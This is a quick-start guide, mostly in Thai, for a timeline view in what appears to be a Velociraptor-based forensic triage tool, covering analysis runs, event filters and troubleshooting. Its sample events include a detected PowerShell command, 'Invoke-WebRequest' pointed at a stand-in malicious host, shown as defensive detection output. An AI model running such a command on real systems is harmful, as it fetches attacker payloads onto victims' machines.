# Timeline Feature - Quick Start Guide

## ✅ API Server ถูก Restart แล้ว!

API server กำลังทำงานด้วย code ใหม่ที่รองรับ Timeline

## ขั้นตอนการใช้งาน:

### 1. เปิด Web Interface

```
http://localhost:5173
```

### 2. รัน Triage Analysis ใหม่

1. ไปที่ **Triage Analysis** page
2. เลือก **Client** จาก dropdown
3. เลือก **Tools** ที่ต้องการ (แนะนำ):
   - ✅ Netstat (network connections)
   - ✅ Windows Event Logs - RDP Auth
   - ✅ Windows Event Logs - Cleared
   - ✅ Windows Event Logs - PowerShell
   - ✅ Prefetch
   - ✅ UserAssist
   - ✅ Scheduled Tasks
4. คลิก **Start Analysis**
5. รอจนเสร็จ (อาจใช้เวลา 1-5 นาที)

### 3. ดู Timeline

หลังจาก analysis เสร็จ จะเห็น:

- **🕐 Activity Timeline** section
- **📊 Total Events**: จำนวน events ทั้งหมด
- **Timeline visualization** พร้อม:
  - Icons แยกตามประเภท
  - Color coding ตาม priority
  - Grouping ตามวันที่
  - รายละเอียดแต่ละ event

### 4. ใช้งาน Timeline Features

**Filter by Event Type:**
- All Events
- Network Connection
- RDP Authentication
- PowerShell Execution
- Log Clearing
- File Access
- และอื่นๆ

**Filter by Time Range:**
- Last Hour
- Last 6 Hours
- Last 24 Hours
- Last 7 Days
- Last 30 Days
- All Time

## ตรวจสอบผลลัพธ์

### ใน Browser Console (F12)

ควรเห็น:
```javascript
Timeline: analysisResults keys: [..., "timeline", ...]
Using timeline data from backend: {events: Array(7190), ...}
```

### ใน Timeline Files

```bash
# ดูไฟล์ timeline ที่สร้าง
ls -lht triage_results/timeline_*.json | head -n 3

# ดูสรุป timeline
cat triage_results/timeline_*.json | jq '.summary'
```

### ใน API Response

```bash
# ตรวจสอบ API response
python test_api_timeline.py
```

## ตัวอย่าง Timeline Events

```
🌐 Network Connection: 192.168.1.100:445 -> 192.168.1.200:54321
   2025-10-06 08:49:48 | Priority: MEDIUM | Tool: netstat

🖥️ RDP Authentication: Administrator
   2025-10-06 08:49:43 | Priority: MEDIUM | Tool: Windows Event Logs - RDP Auth
   IP: 192.168.1.50 | Event ID: 4624

🗑️ Event Log Cleared: Security
   2025-10-05 14:00:00 | Priority: HIGH | Tool: Windows Event Logs - Cleared
   Cleared by: Administrator

⚡ PowerShell Execution
   2025-10-05 17:30:00 | Priority: HIGH | Tool: Windows Event Logs - PowerShell
   Script: Invoke-WebRequest -Uri http://malicious.com/...
```

## Expected Results

จากการทดสอบกับข้อมูลจริง:
- **7,190 timeline events** จาก:
  - netstat: 53 events
  - windows_eventlogs_rdp_auth: 7,134 events
  - windows_eventlogs_cleared: 3 events

## Troubleshooting

### ถ้ายังไม่เห็น Timeline:

1. **ตรวจสอบ Browser Console (F12)**
   - ดู console logs
   - ดู Network tab

2. **ตรวจสอบ API Response**
   ```bash
   python test_api_timeline.py
   ```

3. **ดู Backend Logs**
   ```bash
   tail -f velociraptor_agent/velociraptor_agent_debug.log | grep -i timeline
   ```

4. **รัน Diagnosis Script**
   ```bash
   python fix_timeline_issue.py
   ```

### ถ้า API Server หยุดทำงาน:

```bash
# ตรวจสอบ status
curl http://localhost:9001/health

# ถ้าไม่ตอบ ให้ restart:
cd velociraptor_agent
python velociraptor_api.py
```

### Clear Cache และ Restart

```bash
# Quick restart
bash restart_api.sh

# หรือ manual:
pkill -f velociraptor_api.py
find velociraptor_agent -name "*.pyc" -delete
find velociraptor_agent -name "__pycache__" -type d -exec rm -rf {} +
cd velociraptor_agent && python velociraptor_api.py
```

## Files Created

### Timeline JSON Files
- `triage_results/timeline_<client_id>_<timestamp>.json`
- Contains all timeline events
- Can be imported to other tools

### Triage Result Files
- `triage_results/triage_<client_id>_<timestamp>.json`
- Contains all analysis data including timeline

## Technical Details

### Datetime Fields Used

| Tool | Primary Field | Alternative Fields |
|------|--------------|-------------------|
| Netstat | Timestamp | TimeStamp, timestamp |
| Windows Event Logs | EventTime | TimeCreated, SystemTime |
| Scheduled Tasks | Mtime | ModificationTime |
| Amcache | KeyMTime | LastModified |
| UserAssist | LastExecution | LastExecuted |
| Prefetch | LastRunTimes | LastExecuted |
| ShimCache | ModificationTime | ModTime |
| BAM | ExecutionTime | LastExecuted |

### Event Priorities

- **CRITICAL**: Kerberoasting, severe threats
- **HIGH**: Log clearing, explicit logon, PowerShell suspicious activity
- **MEDIUM**: RDP auth, program execution, network connections
- **LOW**: DHCP events, routine activities

## Next Steps

1. ✅ Restart API server → **Done!**
2. 🔄 Run new analysis from web interface
3. 📊 View timeline visualization
4. 🔍 Filter and analyze events
5. 💾 Export timeline data if needed

---

**Current Status**: ✅ API Server Running (PID: 88069)

**Ready to use!** รัน analysis ใหม่แล้วจะเห็น timeline แสดงครบถ้วน! 🎉
